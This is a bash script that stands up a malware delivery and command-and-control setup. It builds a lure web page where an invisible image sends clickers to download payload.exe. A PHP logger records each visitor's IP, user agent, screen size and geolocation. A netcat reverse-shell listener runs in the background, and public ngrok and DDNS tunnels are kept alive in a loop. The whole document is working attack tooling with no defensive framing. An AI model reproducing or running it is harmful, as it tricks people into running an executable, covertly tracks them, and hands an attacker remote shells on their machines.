#!/bin/bash

# CONFIG
PORT="80"
DOMAIN1="shadyBtch.ngrok.dev"
DOMAIN2="jolyn-unticketed-shufflingly.ngrok-free.dev"
DDNS_DOMAIN="all.ddnskey.com"
DDNS_HOST="redd420247.ddns.net"
SSH_PORT="2222"
REVERSE_TUNNEL_PORT="4444"
REVERSE_SHELL_HOST="192.168.1.213"
REVERSE_SHELL_PORT="6969"
REVERSE_SHELL_PUBLIC_PORT="19733"
PAYLOAD_DIR="/home/kali/payload-console"
PAYLOAD_FILE="payload.exe"
IMAGE_TRIGGER="payload.jpg"
LOG_FILE="access.log"
GEO_LOG="geo.log"
NGROK_BIN="/usr/local/bin/ngrok"
TUNNEL_LOG="tunnel_status.log"
LOCAL_USER="kali"

# === Load Config ===
source config.sh

# === Run Modules ===
bash tunnel.sh
bash listener.sh
bash trigger.sh

# CLEANUP + CONFLICT KILL
PID=$(lsof -t -i:$PORT)
[ ! -z "$PID" ] && kill -9 $PID
trap "kill $SERVER_PID; echo '[x] Payload server terminated.'" EXIT

# DDNS SYNC CHECK
RESOLVED_IP=$(nslookup "$DDNS_HOST" | awk '/Address:/ {print $2}' | tail -n1)
PUBLIC_IP=$(curl -s ifconfig.me)
if [ "$RESOLVED_IP" = "$PUBLIC_IP" ]; then
    echo "[+] DDNS is synced"
else
    echo "[-] DDNS mismatch. Using fallback tunnel."
fi

# FILE CHECK
cd "$PAYLOAD_DIR"
for f in "$PAYLOAD_FILE" "$IMAGE_TRIGGER"; do
    [ ! -f "$f" ] && echo "[!] Missing file: $f" && exit 1
done
if [ ! -s "$PAYLOAD_FILE" ]; then
    echo "[!] Payload file is empty. Aborting."
    exit 1
fi

# BUILD index.html
cat <<EOF > index.html
<html>
    <body>
        <img src="${IMAGE_TRIGGER}" style="opacity:0;position:absolute;top:0;left:0;" onclick="window.location.href='/${PAYLOAD_FILE}'">
        <script>
            fetch('/log.php?ua=' + navigator.userAgent + '&res=' + screen.width + 'x' + screen.height).catch(() => {});
        </script>
    </body>
</html>
EOF

# BUILD log.php
cat <<EOF > log.php
<?php
\$ip = \$_SERVER['REMOTE_ADDR'];
\$ua = \$_GET['ua'] ?? \$_SERVER['HTTP_USER_AGENT'];
\$res = \$_GET['res'] ?? 'unknown';
\$geo_json = file_get_contents("http://ip-api.com/json/\$ip");
\$geo = json_decode(\$geo_json, true);
\$city = \$geo['city'] ?? 'unknown';
\$region = \$geo['regionName'] ?? 'unknown';
\$country = \$geo['country'] ?? 'unknown';
\$log = date('c') . " - IP: \$ip - UA: \$ua - RES: \$res - LOCATION: \$city, \$region, \$country\\n";
file_put_contents('${LOG_FILE}', \$log, FILE_APPEND);
file_put_contents('${GEO_LOG}', \$geo_json . "\\n", FILE_APPEND);
?>
EOF

# START LOCAL SERVER
php -S 0.0.0.0:$PORT > /dev/null 2>&1 &
SERVER_PID=$!
echo "[+] Payload server started on port $PORT"

# CONNECT TO HOME NETWORK
echo "[*] Connecting to home network via SSH..."
ssh ${LOCAL_USER}@${DDNS_DOMAIN} -p ${SSH_PORT}

# START REVERSE SHELL LISTENER
echo "[*] Starting reverse shell listener on port ${REVERSE_SHELL_PORT}..."
nohup nc -lvnp ${REVERSE_SHELL_PORT} > ~/listener.log 2>&1 &

# LOG STATUS
echo "[*] Launcher script executed. Tunnel and listener active."

# TRIGGER LOGGING
curl -s http://localhost:$PORT/log.php || true

# DDNS CHECK + NGROK FALLBACK
DDNS_IP=$(dig +short $DDNS_DOMAIN)
if [ -z "$DDNS_IP" ]; then
    echo "[!] DDNS failed. Launching ngrok..."
    $NGROK_BIN http --domain=$DOMAIN1 $PORT > /dev/null 2>&1 &
    sleep 5
    NGROK_URL=$(curl -s http://127.0.0.1:4040/api/tunnels | jq -r '.tunnels[0].public_url')
    echo "[+] Ngrok active: $NGROK_URL"
else
    echo "[+] DDNS resolved: $DDNS_IP"
fi

# LAUNCH NGROK TUNNELS
$NGROK_BIN http --domain=$DOMAIN1 $PORT > /dev/null 2>&1 &
$NGROK_BIN http --domain=$DOMAIN2 $PORT > /dev/null 2>&1 &
$NGROK_BIN tcp $REVERSE_SHELL_PORT > /dev/null 2>&1 &
echo "[+] Ngrok tunnels active"
echo "$(date): Tunnels launched" >> "$TUNNEL_LOG"

# MONITOR TUNNELS
while true; do
    sleep 30
    if ! pgrep -f "$DOMAIN1"; then
        echo "[!] Restarting $DOMAIN1"
        $NGROK_BIN http --domain=$DOMAIN1 $PORT > /dev/null 2>&1 &
    fi
    if ! pgrep -f "$DOMAIN2"; then
        echo "[!] Restarting $DOMAIN2"
        $NGROK_BIN http --domain=$DOMAIN2 $PORT > /dev/null 2>&1 &
    fi
done
